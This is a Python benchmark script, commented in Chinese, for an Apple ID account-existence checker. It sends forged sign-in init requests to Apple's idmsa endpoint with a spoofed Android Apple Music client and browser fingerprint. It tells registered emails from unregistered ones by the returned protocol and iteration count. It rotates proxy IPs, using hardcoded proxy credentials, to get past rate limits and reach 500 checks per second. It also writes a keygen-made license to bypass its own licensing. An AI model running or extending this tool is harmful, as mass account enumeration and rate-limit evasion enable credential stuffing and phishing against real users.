#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""验证:安卓接口(Apple Music Android · idmsa SRP init)能否突破 500/s。

重建已删的 _probe_android_expand_burst.py(只剩 .pyc)。

安卓接口 = POST https://idmsa.apple.com/appleauth/auth/signin/init
  UA: AppleMusic/4.9.0 (com.apple.android.music; Android 13) okhttp/4.12.0
  body: {"accountName": <email>, "a": <随机256字节 base64>, "protocols": ["s2k","s2k_fo"]}
  —— 服务器 init 阶段不校验 SRP 的 a,发随机值即可拿到判据。
  存在性答案直接在 200 响应里(无单独 validate 步):
    REG   → protocol=s2k_fo, iteration 极小(实测 ~854,区间 33–1856)
    UNREG → protocol=s2k,    iteration ~2万(实测 ~20606,区间 20037–20959)

为什么它可能到 500/s:这是 init 类调用,答案即到手,不经过 Web CREATE 那道
"验证接口账号级 ~100/s 共享墙";init 随 fresh IP 近线性扩展(历史 200 IP=67/s、503<3%)。
本脚本实测其吞吐天花板与 503 曲线,并用"两池独立"的 iprocket+bestgo 做单/双账号对照。

用法:
  python bench_android_500.py --mode judge         # 只跑判空扩样复现(便宜)
  python bench_android_500.py --mode sweep         # 单进程线程扫描,看 503 拐点
  python bench_android_500.py --mode push          # 多进程冲刺 500/s(单账号 vs 双账号)
  python bench_android_500.py --mode all           # 全跑(默认)
成本:judge ~20 请求;sweep 每档 ~窗口秒×速率;push 每格 ~窗口秒×速率。全用随机假邮箱测速率。
"""
import os
import sys
import json
import time
import uuid
import base64
import random
import argparse
import threading
import multiprocessing as mp
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
try:
    sys.stdout.reconfigure(encoding='utf-8')
except Exception:
    pass

URL = 'https://idmsa.apple.com/appleauth/auth/signin/init'
UA = 'AppleMusic/4.9.0 (com.apple.android.music; Android 13) okhttp/4.12.0'
SVC = 'd39ba9916b7251055b22c7f910e2ea796ee65e98b2ddecea8f5dde8d9d1a815d'
IPROCKET = 'unlimited.iprocket.io:12000:USERpcVTjw-zone-custom:5DZ7S6'
BESTGO = 'us.urp.bestgo.work:12000:USER242214-zone-custom:a52630'
OUTDIR = os.path.join(HERE, '_android500')

# 判据区间(用户评审给定 + 本机实活复现)
REG_ITER_MAX = 5000       # REG iteration 上界(实测 33–1856,留裕度)
UNREG_ITER_MIN = 15000    # UNREG iteration 下界(实测 20037–20959,留裕度)


def _headers():
    return {'user-agent': UA, 'accept': 'application/json', 'content-type': 'application/json',
            'origin': 'https://idmsa.apple.com', 'referer': 'https://idmsa.apple.com/',
            'x-apple-widget-key': SVC, 'x-apple-oauth-client-id': SVC,
            'x-requested-with': 'XMLHttpRequest'}


def _body(email):
    return {'accountName': email, 'a': base64.b64encode(os.urandom(256)).decode(),
            'protocols': ['s2k', 's2k_fo']}


def _rand_unreg():
    return 'benchprobe_%s@testmail.local' % uuid.uuid4().hex[:10]


def _classify(status, j):
    """→ 'reg' | 'unreg' | 'ambig' | 'http<code>'。reg/unreg 都算 ok200(有效判定)。"""
    if status != 200:
        return 'http%d' % status
    if not isinstance(j, dict) or 'iteration' not in j:
        return 'ambig'
    it = j.get('iteration', 0)
    proto = j.get('protocol', '')
    if proto == 's2k_fo' or (isinstance(it, int) and 0 < it <= REG_ITER_MAX):
        return 'reg'
    if proto == 's2k' or (isinstance(it, int) and it >= UNREG_ITER_MIN):
        return 'unreg'
    return 'ambig'


def _shot(base_proxy, email):
    """一枪:全新 sticky 出口 IP,打一次 init,返回分类标签。"""
    import check_appleid_create as eng
    from curl_cffi import requests as rq
    tag = 'as%s' % uuid.uuid4().hex[:7]
    pxy = eng._apply_sticky_proxy(base_proxy, tag)
    s = rq.Session()
    s.proxies = {'http': pxy, 'https': pxy}
    try:
        r = s.post(URL, headers=_headers(), json=_body(email), timeout=20,
                   impersonate='chrome', allow_redirects=False)
        try:
            j = r.json()
        except Exception:
            j = None
        return _classify(r.status_code, j), (j if isinstance(j, dict) else {})
    except Exception as e:
        return 'err:%s' % type(e).__name__, {}
    finally:
        s.close()


# ── license/secrets 初始化(子进程各自调一次)──
def _init_engine():
    import license_guard
    import keygen
    open(os.path.join(HERE, 'license.key'), 'w', encoding='utf-8').write(
        keygen.make_license(license_guard.machine_code()))
    import check_appleid_create as eng
    eng._ensure_secrets(HERE)
    return eng


# ══════════════════════════════════════════════════════════════════════
# Part A —— 判空扩样复现
# ══════════════════════════════════════════════════════════════════════
def mode_judge(n_reg=12, n_unreg=8):
    eng = _init_engine()
    base = eng.parse_proxy(IPROCKET)
    reg_pool = []
    for fn in ('_compare_routes/reg_candidates_authkit.txt', '_compare_routes/reg_candidates_batch2.txt'):
        p = os.path.join(HERE, fn)
        if os.path.exists(p):
            with open(p, encoding='utf-8', errors='ignore') as f:
                reg_pool += [ln.strip() for ln in f if '@' in ln]
    random.shuffle(reg_pool)
    reg_pool = reg_pool[:n_reg]
    samples = [(e, 'REG?') for e in reg_pool] + [(_rand_unreg(), 'UNREG') for _ in range(n_unreg)]

    print('[A] 判空扩样复现:%d 候选REG + %d 随机UNREG,各打一枪 signin/init' % (len(reg_pool), n_unreg))
    rows = []
    with ThreadPoolExecutor(max_workers=12) as ex:
        futs = {ex.submit(_shot, base, em): (em, gt) for em, gt in samples}
        for fut in futs:
            em, gt = futs[fut]
            lab, j = fut.result()
            it = j.get('iteration'); proto = j.get('protocol')
            rows.append({'email': em, 'gt': gt, 'pred': lab, 'iteration': it, 'protocol': proto})
            print('  %-32s GT=%-6s pred=%-6s iter=%-6s proto=%s' % (em, gt, lab, it, proto))

    reg_iters = sorted(r['iteration'] for r in rows if r['pred'] == 'reg' and isinstance(r['iteration'], int))
    unreg_iters = sorted(r['iteration'] for r in rows if r['pred'] == 'unreg' and isinstance(r['iteration'], int))
    overlap = (reg_iters and unreg_iters and max(reg_iters) >= min(unreg_iters))
    decidable = sum(1 for r in rows if r['pred'] in ('reg', 'unreg'))
    res = {
        'n': len(rows), 'decidable': decidable,
        'reg_n': len(reg_iters), 'reg_iter_range': [min(reg_iters), max(reg_iters)] if reg_iters else None,
        'unreg_n': len(unreg_iters), 'unreg_iter_range': [min(unreg_iters), max(unreg_iters)] if unreg_iters else None,
        'iteration_overlap': bool(overlap), 'rows': rows,
    }
    print('\n  --- 规则汇总 ---')
    print('  REG   n=%d iter区间=%s' % (len(reg_iters), res['reg_iter_range']))
    print('  UNREG n=%d iter区间=%s' % (len(unreg_iters), res['unreg_iter_range']))
    print('  可判定 %d/%d | iteration 交集: %s' % (decidable, len(rows), '有 ✗' if overlap else '无 ✅'))
    return res


# ══════════════════════════════════════════════════════════════════════
# Part B —— 吞吐 burst(时间盒窗口)
# ══════════════════════════════════════════════════════════════════════
def _burst_window(base_proxy_raw, concurrency, duration, reuse=False, rotate=15,
                  rotate_on_503=True, consec503_rotate=2):
    """单进程:concurrency 条线程,各自循环打枪 duration 秒。返回计数。
    reuse=False:每枪全新 sticky IP(隔离 per-IP,但高并发卡隧道建立)。
    reuse=True :每 worker 持有一个 sticky IP 复用,连打 rotate 次或遇 err/401/421 才换 IP;
                rotate_on_503=True 时连续 consec503_rotate 次 503 也换 IP(避免单 IP 死磕)。"""
    eng = __import__('check_appleid_create')
    from curl_cffi import requests as rq
    base = eng.parse_proxy(base_proxy_raw)
    counts = {}
    lock = threading.Lock()
    stop = threading.Event()

    def bump(key):
        with lock:
            counts[key] = counts.get(key, 0) + 1

    def worker_fresh():
        while not stop.is_set():
            lab, _ = _shot(base, _rand_unreg())
            bump(lab if lab in ('reg', 'unreg', 'ambig') else
                 (lab if lab.startswith('http') else 'err'))

    def _new_sess():
        tag = 'ru%s' % uuid.uuid4().hex[:7]
        pxy = eng._apply_sticky_proxy(base, tag)
        s = rq.Session()
        s.proxies = {'http': pxy, 'https': pxy}
        return s

    def worker_reuse():
        s = _new_sess()
        uses = 0
        c503 = 0
        while not stop.is_set():
            try:
                r = s.post(URL, headers=_headers(), json=_body(_rand_unreg()),
                           timeout=20, impersonate='chrome', allow_redirects=False)
                try:
                    j = r.json()
                except Exception:
                    j = None
                lab = _classify(r.status_code, j if isinstance(j, dict) else None)
                bump(lab if lab in ('reg', 'unreg', 'ambig') else
                     (lab if lab.startswith('http') else 'err'))
                uses += 1
                if r.status_code == 503:
                    c503 += 1
                else:
                    c503 = 0
                rot = (uses >= rotate or r.status_code in (421, 401) or
                       (rotate_on_503 and c503 >= consec503_rotate))
            except Exception:
                bump('err')
                rot = True
                c503 = 0
            if rot:
                try:
                    s.close()
                except Exception:
                    pass
                s = _new_sess()
                uses = 0
                c503 = 0

    tgt = worker_reuse if reuse else worker_fresh
    ths = [threading.Thread(target=tgt) for _ in range(concurrency)]
    t0 = time.time()
    for t in ths:
        t.start()
    time.sleep(duration)
    stop.set()
    for t in ths:
        t.join(timeout=25)
    el = max(0.1, time.time() - t0)
    total = sum(counts.values())
    ok = counts.get('reg', 0) + counts.get('unreg', 0)
    return {'concurrency': concurrency, 'reuse': reuse, 'elapsed': round(el, 1), 'total': total,
            'ok200': ok, 'http503': counts.get('http503', 0), 'http404': counts.get('http404', 0),
            'ambig': counts.get('ambig', 0), 'err': counts.get('err', 0),
            'attempt_rps': round(total / el, 1), 'ok_rps': round(ok / el, 1),
            'p503': round(100 * counts.get('http503', 0) / max(1, total), 1), 'counts': counts}


def _mp_worker(base_proxy_raw, concurrency, duration, q, reuse=True,
               rotate=15, rotate_on_503=True, consec503_rotate=2):
    _init_engine()
    q.put(_burst_window(base_proxy_raw, concurrency, duration, reuse=reuse,
                        rotate=rotate, rotate_on_503=rotate_on_503,
                        consec503_rotate=consec503_rotate))


def _run_mp(account_procs, duration, rotate=15, rotate_on_503=True, consec503_rotate=2):
    """account_procs: [(proxy_raw, concurrency), ...] 每项一个进程。聚合 ok_rps。"""
    q = mp.Queue()
    procs = []
    for proxy_raw, conc in account_procs:
        p = mp.Process(target=_mp_worker,
                       args=(proxy_raw, conc, duration, q, True, rotate,
                             rotate_on_503, consec503_rotate))
        p.start()
        procs.append(p)
    for p in procs:
        p.join(timeout=duration + 90)
    parts = []
    while not q.empty():
        parts.append(q.get())
    return {'agg_ok_rps': round(sum(p['ok_rps'] for p in parts), 1),
            'agg_attempt_rps': round(sum(p['attempt_rps'] for p in parts), 1),
            'agg_p503': round(sum(p['http503'] for p in parts) * 100 /
                              max(1, sum(p['total'] for p in parts)), 1),
            'parts': parts}


def mode_sweep(grid, duration):
    _init_engine()
    print('[B1] 单进程线程扫描(iprocket),每档 %ds,看 503 拐点与单进程天花板' % duration)
    cells = []
    for c in grid:
        cell = _burst_window(IPROCKET, c, duration)
        print('  并发=%-4d → attempt %.1f/s | ok200 %.1f/s | 503%% %.1f | 404 %d err %d'
              % (c, cell['attempt_rps'], cell['ok_rps'], cell['p503'],
                 cell['http404'], cell['err']))
        cells.append(cell)
    return {'cells': cells}


def mode_tune(grid, proc_conc, procs, duration):
    """单账号,扫 rotate × rotate_on_503 组合,找 ok200 甜点。"""
    print('[B1.5] 单账号 rotate 甜点扫描(并发=%d × %d 进程 × %ds)' % (proc_conc, procs, duration))
    rows = []
    for rotate in grid:
        for rot503 in (True, False):
            r = _run_mp([(IPROCKET, proc_conc)] * procs, duration,
                        rotate=rotate, rotate_on_503=rot503, consec503_rotate=2)
            row = {'rotate': rotate, 'rotate_on_503': rot503,
                   'ok_rps': r['agg_ok_rps'], 'attempt_rps': r['agg_attempt_rps'],
                   'p503': r['agg_p503'], 'err': sum(p['err'] for p in r['parts'])}
            rows.append(row)
            print('  rotate=%-3d rot503=%-5s → ok %.1f/s attempt %.1f/s 503%% %.1f err %d'
                  % (rotate, rot503, row['ok_rps'], row['attempt_rps'], row['p503'], row['err']))
    best = max(rows, key=lambda x: x['ok_rps'])
    print('  甜点: rotate=%d rot503=%s → ok %.1f/s' % (best['rotate'], best['rotate_on_503'], best['ok_rps']))
    return {'rows': rows, 'best': best}


def mode_push(proc_conc, procs_per_acct, duration, rotate=15, rotate_on_503=True):
    print('[B2] 多进程冲刺 500/s(proc并发=%d × 进程数, rotate=%d rot503=%s)'
          % (proc_conc, rotate, rotate_on_503))
    print('  A) 单账号 iprocket × %d 进程,%ds…' % (procs_per_acct, duration))
    a = _run_mp([(IPROCKET, proc_conc)] * procs_per_acct, duration,
                rotate=rotate, rotate_on_503=rotate_on_503)
    print('    单账号聚合 ok200 %.1f/s(attempt %.1f/s,503%% %.1f)'
          % (a['agg_ok_rps'], a['agg_attempt_rps'], a['agg_p503']))
    print('  B) 双账号 iprocket+bestgo × %d 进程/账号,%ds…' % (procs_per_acct, duration))
    b = _run_mp([(IPROCKET, proc_conc)] * procs_per_acct +
                [(BESTGO, proc_conc)] * procs_per_acct, duration,
                rotate=rotate, rotate_on_503=rotate_on_503)
    print('    双账号聚合 ok200 %.1f/s(attempt %.1f/s,503%% %.1f)'
          % (b['agg_ok_rps'], b['agg_attempt_rps'], b['agg_p503']))
    best = max(a['agg_ok_rps'], b['agg_ok_rps'])
    verdict = ('BREAKS_500' if best >= 500 else
               'CLOSE' if best >= 300 else 'BELOW_500')
    return {'single_account': a, 'dual_account': b, 'best_ok_rps': best, 'verdict': verdict}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--mode', choices=['judge', 'sweep', 'tune', 'push', 'all'], default='all')
    ap.add_argument('--sweep-grid', default='50,100,200,400')
    ap.add_argument('--sweep-dur', type=int, default=15)
    ap.add_argument('--push-conc', type=int, default=200, help='每进程线程并发')
    ap.add_argument('--push-procs', type=int, default=4, help='每账号进程数')
    ap.add_argument('--push-dur', type=int, default=25)
    ap.add_argument('--rotate', type=int, default=15, help='每 IP 最多连打次数后轮换')
    ap.add_argument('--no-rotate-on-503', action='store_true', help='503 时不换 IP(低 churn,易撞 per-IP 墙)')
    ap.add_argument('--tune-grid', default='5,10,15,20,30')
    args = ap.parse_args()

    os.makedirs(OUTDIR, exist_ok=True)
    report = {'started': datetime.now().isoformat(timespec='seconds'), 'endpoint': URL}

    if args.mode in ('judge', 'all'):
        report['judge'] = mode_judge()
    if args.mode in ('sweep', 'all'):
        grid = [int(x) for x in args.sweep_grid.split(',') if x.strip()]
        report['sweep'] = mode_sweep(grid, args.sweep_dur)
    if args.mode == 'tune':
        grid = [int(x) for x in args.tune_grid.split(',') if x.strip()]
        report['tune'] = mode_tune(grid, args.push_conc, args.push_procs, args.push_dur)
    if args.mode in ('push', 'all'):
        rot503 = not args.no_rotate_on_503
        if args.mode == 'all' and 'tune' in report:
            b = report['tune']['best']
            args.rotate = b['rotate']
            rot503 = b['rotate_on_503']
        report['push'] = mode_push(args.push_conc, args.push_procs, args.push_dur,
                                   rotate=args.rotate, rotate_on_503=rot503)

    report['finished'] = datetime.now().isoformat(timespec='seconds')
    if 'push' in report:
        v = report['push']['verdict']
        report['conclusion'] = {
            'BREAKS_500': '✅ 安卓接口可突破 500/s',
            'CLOSE': '⚠ 接近但未稳过 500/s(需再加进程/账号)',
            'BELOW_500': '❌ 当前配置未到 500/s',
        }[v] + ' | 峰值 ok200 %.1f/s' % report['push']['best_ok_rps']
        print('\n' + '=' * 70 + '\n结论:' + report['conclusion'] + '\n' + '=' * 70)

    outp = os.path.join(OUTDIR, 'android500_report.json')
    with open(outp, 'w', encoding='utf-8') as f:
        json.dump(report, f, ensure_ascii=False, indent=2)
    print('[%s] 完整结果 JSON: %s' % (datetime.now().strftime('%H:%M:%S'), outp))


if __name__ == '__main__':
    mp.freeze_support()
    main()
